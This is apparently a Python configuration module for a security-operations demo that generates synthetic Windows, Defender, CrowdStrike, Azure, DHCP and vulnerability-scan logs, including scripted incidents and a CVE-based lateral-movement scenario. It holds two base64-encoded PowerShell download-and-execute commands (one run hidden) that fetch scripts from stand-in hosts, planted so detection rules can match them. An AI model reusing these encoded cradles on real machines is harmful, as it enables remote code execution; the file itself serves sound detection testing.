"""Shared configuration for the demo data generators.

All knobs the user is likely to want to tune live here. Generator notebooks
import this module; gen_all.py overrides the volume and the scale from its job
parameters (_params.apply_params).
"""

# ─── Volume layout ─────────────────────────────────────────────────────────
# All generated raw files go under this UC volume base path.
VOLUME_BASE = "/Volumes/main/soc_demo/raw"

# Subdirectory names per source (one per generator). The UC volume directory
# tree is: {VOLUME_BASE}/{SOURCE_DIRS[name]}/{YYYY-MM-DD}/<file>.
SOURCE_DIRS = {
    "windows_events_xml": "raw_windows_events_xml",
    "defender_xdr":       "raw_defender_xdr",
    "crowdstrike_fdr":    "raw_crowdstrike_fdr",
    "azure_entra":        "raw_azure_entra",
    "azure_activity":     "raw_azure_activity",
    "zeek_dhcp":          "raw_zeek_dhcp",
    "trivy":              "raw_trivy",
}

# ─── Mode ──────────────────────────────────────────────────────────────────
# "seed"   — generate SEED_HISTORY_DAYS of historical data anchored at now
# "stream" — generate STREAM_WINDOW_HOURS of fresh data ending at now
MODE = "seed"

# ─── Reproducibility ───────────────────────────────────────────────────────
RANDOM_SEED = 1337

# ─── Population sizes ──────────────────────────────────────────────────────
N_USERS = 100
N_ADMIN_USERS = 10
N_ENDPOINTS = 100
N_SERVERS = 50

# ─── Window sizes ──────────────────────────────────────────────────────────
SEED_HISTORY_DAYS = 30
STREAM_WINDOW_HOURS = 24

# ─── Density ───────────────────────────────────────────────────────────────
# 500k events / generator / 24h. Scales linearly with the mode window.
EVENTS_PER_DAY_TARGET = 500_000

# ─── Streaming batch size ──────────────────────────────────────────────────
# Generators write events in batches of this size to bound driver memory.
# 50k events × ~1-3 KB/event ≈ 50-150 MB per batch — comfortably below
# typical driver heap limits and avoids OOM on large seed runs.
GEN_CHUNK_SIZE = 50_000

# ─── Fan-out ───────────────────────────────────────────────────────────────
# The generator job runs one task per source and shard (resources/generator.job.yml). A task writes the
# background chunks i with i % SHARDS == SHARD; shard 0 also writes the scripted incidents and the sources
# without chunks. gen_all.py sets both from its widgets; 0 of 1 = everything.
SHARD = 0
SHARDS = 1

# Windows events: one folder per group of parsers under raw_windows_events_xml/, each its own Lakewatch
# datasource (datasources.yaml), so the groups ingest in parallel. An event goes to the group whose parser
# would claim it first in the parser order of the source: every Security-channel or
# Security-Auditing event to "security", then every Sysmon event to "sysmon", then the rest to "other"
# (tests/test_source_folders.py checks this against the parser claims).
WINDOWS_SECURITY_PROVIDER = "Microsoft-Windows-Security-Auditing"
WINDOWS_SYSMON_PROVIDER = "Microsoft-Windows-Sysmon"

# The same for CrowdStrike (by event_simpleName) and Defender XDR (by category; the TVM rows have none):
# the folder of the parser that claims the event first in the parser order of the source. A value
# that is not listed goes to the folder of the catch-all parser (crowdstrike_other, defender_other_events).
# tests/test_source_folders.py checks every value the generators write against the parser claims.
CROWDSTRIKE_FOLDERS = {
    "ProcessRollup2": "process", "SyntheticProcessRollup2": "process", "EndOfProcess": "process",
    "NetworkConnectIP4": "network",
    "DnsRequest": "dns", "SuspiciousDnsRequest": "dns",
}
CROWDSTRIKE_DEFAULT_FOLDER = "other"
DEFENDER_FOLDERS = {
    "AdvancedHunting-DeviceProcessEvents": "device", "AdvancedHunting-DeviceNetworkEvents": "device",
    "AdvancedHunting-DeviceLogonEvents": "device", "AdvancedHunting-DeviceFileEvents": "device",
    "AdvancedHunting-EmailEvents": "email", "AdvancedHunting-EmailUrlInfo": "email",
}
DEFENDER_DEFAULT_FOLDER = "alert"
DEFENDER_TVM_FOLDER = "tvm"

# gzip the raw files (_utils.write_file). gen_all.py turns it on for the job (widget `compress`); off here,
# so the tests read plain files.
COMPRESS_RAW = False

# ─── Driver-side parallelism ───────────────────────────────────────────────
# Number of worker processes for background-chunk generation. None = auto
# (uses os.cpu_count() capped by the actual number of chunks). 1 disables
# the pool and runs everything inline (preserves the old single-threaded
# behavior — useful for debugging or tiny runs).
GEN_MAX_WORKERS = None

# ─── Incident re-firing ────────────────────────────────────────────────────
# Probability that a stream-mode run re-fires a scripted incident with a
# fresh "now-anchored" timestamp. 1.0 = always fire one. 0.0 = never.
STREAM_INCIDENT_PROBABILITY = 1.0
# Set by _state.prepare_window: False for a catch-up stream run shorter than STREAM_WINDOW_HOURS
# (for example the first daily run soon after a seed). Such a run writes background data only, so the
# scripted incidents are not planted twice within a few hours. Continuous activity (the C2 beacons of
# incident J, the incident D baseline, account lifecycle) is written in every run.
PLANT_INCIDENTS = True

# ─── CVE references for incident B (Defender alerts) ───────────────────────
# When True, the Defender generator queries CVE_TABLE at runtime and picks 14
# recent CVEs with state='PUBLISHED' AND ssvc_exploitation='active'.
# When False, falls back to CVE_FALLBACK.
CVE_DYNAMIC = False
# Fully-qualified table holding CVE metadata (catalog.schema.table).
# ─── Reference tables ──────────────────────────────────────────────────────
# Reference data that only build_inventory_fixture.py reads (a maintainer tool). The demo runs
# from the pinned fixture and never queries these tables; the fixture fingerprint hashes their
# names, so after a rename rewrite the fingerprint (see README.md). Full names derive from
# REF_CATALOG / REF_SCHEMA; override a single table by editing its line.
REF_CATALOG = "reference"
REF_SCHEMA = "vulnerability"
CVE_TABLE = f"{REF_CATALOG}.{REF_SCHEMA}.cves_v5"
OSV_TABLE = f"{REF_CATALOG}.{REF_SCHEMA}.osv_vulnerabilities"
CWE_ATTACK_BRIDGE_TABLE = f"{REF_CATALOG}.{REF_SCHEMA}.cwe_capec_attack"
MITRE_SCHEMA = f"{REF_CATALOG}.mitre_ref"
CVE_FALLBACK = [
    "CVE-2025-59287",   # WSUS RCE — used in the existing demo
    "CVE-2025-31125",   # placeholder fallback
    "CVE-2025-31161",   # placeholder fallback
    "CVE-2025-22230",   # placeholder fallback
    "CVE-2024-49138",   # placeholder fallback
    "CVE-2024-9680",    # placeholder fallback
    "CVE-2024-43093",   # placeholder fallback
    "CVE-2024-38112",   # placeholder fallback
    "CVE-2024-30051",   # placeholder fallback
    "CVE-2024-26169",   # placeholder fallback
    "CVE-2024-21412",   # placeholder fallback
    "CVE-2023-36884",   # placeholder fallback
    "CVE-2023-29336",   # placeholder fallback
    "CVE-2023-3079",    # placeholder fallback
]

# ─── Incident A payload ───────────────────────────────────────────────────
# The encoded PowerShell of incident A: base64 (UTF-16LE) of
#   $client = New-Object System.Net.WebClient; IEX $client.DownloadString('http://c2.example.bad/stage1.ps1')
# The full string, so that encoded-command rules (20+ base64 characters) match it.
ENCODED_PS_COMMAND_LINE = (
    "powershell.exe -EncodedCommand "
    "JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ADsAIABJAEUAWAAgACQAYwBsAGkAZQBuAHQALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AYwAyAC4AZQB4AGEAbQBwAGwAZQAuAGIAYQBkAC8AcwB0AGEAZwBlADEALgBwAHMAMQAnACkA")

# The hidden PowerShell of incident H's foothold on bob.target's host: base64 (UTF-16LE) of
#   IEX (New-Object Net.WebClient).DownloadString('http://stage2.example.bad/b.ps1')
FOOTHOLD_PS_COMMAND_LINE = (
    "powershell.exe -NoProfile -W Hidden -enc "
    "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AcwB0AGEAZwBlADIALgBlAHgAYQBtAHAAbABlAC4AYgBhAGQALwBiAC4AcABzADEAJwApAA==")

# ─── Tenant + domain identity ──────────────────────────────────────────────
TENANT_ID = "2e81510d-ff1c-4928-a105-5ce56da6045f"   # fake but stable
ORG_DOMAIN = "contoso.com"
AZURE_SUBSCRIPTION_ID = "8fa901a4-1f8c-4263-9d68-9e1c4ea3bbd0"   # fake but stable

# ─── Graph-enablement knobs (incidents G/H/I + structural background) ───────
# Fraction of Windows background logons that are host->host / admin->server
# (rather than user->endpoint). Gives the graph real lateral structure.
BACKGROUND_HOST_TO_HOST_PROB = 0.06

# Departments used to bias background logons so communities are detectable.
DEPARTMENTS = ("finance", "engineering", "sales", "it", "hr")

# Lateral-movement path role order, after the entry endpoint (win_ep05).
# Ends at the crown jewel (the domain controller).
LATERAL_PATH_ROLES = ("fileshare", "sql", "dc")

# Number of distinct internal hosts that touch the attacker infra (Incident I).
INFRA_FANIN_HOSTS = 8

# ─── C2 beaconing (Incident J) ───────────────────────────────────────────────
# Master switch for the periodic-beacon incident.
BEACON_ENABLED = True

# Fraction of background network/DNS events that target a benign EXTERNAL dest
# (vs the internal 10.x default). Gives the Beaconing Scope viz a human-browsing
# scatter to contrast the beacon clusters against. Timestamps stay random-diurnal
# (high inter-arrival variance).
BENIGN_EXTERNAL_PROB = 0.15

# ─── Zeek DHCP (dhcp_activity source) ────────────────────────────────────────
# DHCP is a low-volume, cast-driven source: one lease acquisition per endpoint
# at the window start plus periodic renewals — NOT tied to EVENTS_PER_DAY_TARGET.
# Static-lease model: each endpoint keeps its deterministic cast IP for the whole
# window (mac <-> hostname <-> ip bindings stay stable; no IP churn modelled).
DHCP_ENABLED = True
DHCP_SERVER_IP = "10.4.0.5"        # corporate DHCP server (-> dst_endpoint.ip)
DHCP_DOMAIN = "lab.local"          # domain option handed to clients
DHCP_LEASE_SECONDS = 86400         # 24h lease
DHCP_RENEWAL_FRACTION = 0.5        # renew at ~T1 (half the lease elapsed)
DHCP_RENEWAL_JITTER = 0.1          # ±10% jitter on the renewal cadence

# ─── Vulnerability exposure (Defender TVM + Trivy) ─────────────────────────
# Software inventory + vulnerability findings for the cast. Off = the other
# generators produce exactly the same files as before.
EXPOSURE_ENABLED = True
# Pinned output of build_inventory_fixture.py (relative to this directory).
EXPOSURE_FIXTURE_PATH = "fixtures/inventory_matches.json"

# Host selectors: "endpoint:Windows", "endpoint:Mac", "server:<role>".
# Plants and isolated findings must be SSVC-active and reach >= 1 ATT&CK
# technique (verified 2026-10-05; Zerologon and Log4Shell do not qualify).
# The incident-G logons always follow cast.lateral_path (WIN-EP05 -> ...);
# changing entry_host/path_roles moves the plants, not those logons.
_ALL_SERVER_ROLES = ("fileshare", "exchange", "sql", "web", "vpn", "backup", "monitor")
EXPOSURE_SCENARIO = {
    "entry_host": "WIN-EP05",
    "path_roles": LATERAL_PATH_ROLES,
    "crown_jewel_role": "dc",
    # Per hop ("entry" or a path role): a plant references a catalogue item and
    # gives explicit CVE ids ("cves") or selection criteria ("select":
    # {"min_reach": int, "limit": int}; SSVC-active is always required).
    "plants": {
        "entry":     [{"source": "tvm",   "item": "microsoft:outlook_2016",
                       "cves": ["CVE-2023-23397"]}],
        "fileshare": [{"source": "tvm",   "item": "microsoft:windows_server_2022",
                       "cves": ["CVE-2025-33073"]}],
        "sql":       [{"source": "trivy", "item": "pypi:langflow",
                       "cves": ["CVE-2026-0770"]}],
        "dc":        [{"source": "tvm",   "item": "microsoft:windows_server_2025",
                       "cves": ["CVE-2024-49039"]}],
    },
    # Exploitable findings on servers with no outgoing logons (true negatives
    # for the exposure-path query). host_role -> first server of that role.
    "isolated": [
        {"host_role": "web",     "source": "trivy", "item": "npm:vite",
         "cves": ["CVE-2025-31125"]},
        {"host_role": "monitor", "source": "trivy", "item": "debian9:zabbix",
         "cves": ["CVE-2022-23134"]},
    ],
    # Non-exploited background CVEs per installed TVM product.
    "contrast_per_product": 3,
    # Share of background findings that disappear (patched) during the window.
    "patch_rate": 0.2,
    "catalogue": {
        # version = vulnerable build (plant hosts); patched_version = everyone else.
        # cve_vendor / cve_product_like match cves_v5.affected_products.
        "tvm": [
            {"key": "microsoft:windows_11", "vendor": "microsoft", "name": "windows_11",
             "os": {"platform": "Windows11", "arch": "x64"},
             "version": "10.0.22631.3880", "patched_version": "10.0.22631.4317",
             "cve_vendor": "Microsoft", "cve_product_like": "Windows 11 Version 23H2%",
             "recommended_update": "October 2025 Security Updates",
             "recommended_update_id": "5044285", "hosts": ["endpoint:Windows"]},
            {"key": "apple:macos", "vendor": "apple", "name": "macos",
             "os": {"platform": "macOS", "arch": "arm64"},
             "version": "14.5", "patched_version": "14.7",
             "cve_vendor": "Apple", "cve_product_like": "macOS",
             "recommended_update": "Update macOS to 14.7",
             "recommended_update_id": "", "hosts": ["endpoint:Mac"]},
            {"key": "microsoft:outlook_2016", "vendor": "microsoft", "name": "outlook_2016",
             "version": "16.0.5387.1000", "patched_version": "16.0.5422.1000",
             "cve_vendor": "Microsoft", "cve_product_like": "Microsoft Outlook 2016%",
             "recommended_update": "Update Microsoft Outlook 2016",
             "recommended_update_id": "", "hosts": ["endpoint:Windows"]},
            {"key": "google:chrome", "vendor": "google", "name": "chrome",
             "version": "126.0.6478.126", "patched_version": "130.0.6723.69",
             "cve_vendor": "Google", "cve_product_like": "Chrome",
             "recommended_update": "Update Chrome to 130.0.6723.69",
             "recommended_update_id": "", "hosts": ["endpoint:Windows", "endpoint:Mac"]},
            {"key": "microsoft:windows_server_2022", "vendor": "microsoft",
             "name": "windows_server_2022",
             "os": {"platform": "WindowsServer2022", "arch": "x64"},
             "version": "10.0.20348.2582", "patched_version": "10.0.20348.2762",
             "cve_vendor": "Microsoft", "cve_product_like": "Windows Server 2022",
             "recommended_update": "October 2025 Security Updates",
             "recommended_update_id": "5044281",
             "hosts": [f"server:{r}" for r in _ALL_SERVER_ROLES]},
            {"key": "microsoft:windows_server_2025", "vendor": "microsoft",
             "name": "windows_server_2025",
             "os": {"platform": "WindowsServer2025", "arch": "x64"},
             "version": "10.0.26100.1742", "patched_version": "10.0.26100.2033",
             "cve_vendor": "Microsoft", "cve_product_like": "Windows Server 2025",
             "recommended_update": "October 2025 Security Updates",
             "recommended_update_id": "5044284", "hosts": ["server:dc"]},
        ],
        # ecosystem / package are OSV values; target is the Trivy Results[].Target.
        "trivy": [
            {"key": "pypi:langflow", "ecosystem": "PyPI", "package": "langflow",
             "target": "opt/langflow/.venv", "hosts": []},
            {"key": "npm:vite", "ecosystem": "npm", "package": "vite",
             "target": "srv/app/node_modules", "hosts": []},
            {"key": "debian9:zabbix", "ecosystem": "Debian:9", "package": "zabbix",
             "target": "zabbix/zabbix-server-mysql:3.0 (debian 9.13)", "hosts": []},
            {"key": "pypi:requests", "ecosystem": "PyPI", "package": "requests",
             "target": "opt/tools/.venv",
             "hosts": ["server:web", "server:monitor", "server:backup", "server:sql"]},
            {"key": "npm:lodash", "ecosystem": "npm", "package": "lodash",
             "target": "srv/app/node_modules", "hosts": ["server:web"]},
            {"key": "maven:jackson-databind", "ecosystem": "Maven",
             "package": "com.fasterxml.jackson.core:jackson-databind",
             "target": "opt/reporting/lib", "hosts": ["server:sql", "server:backup"]},
        ],
    },
}
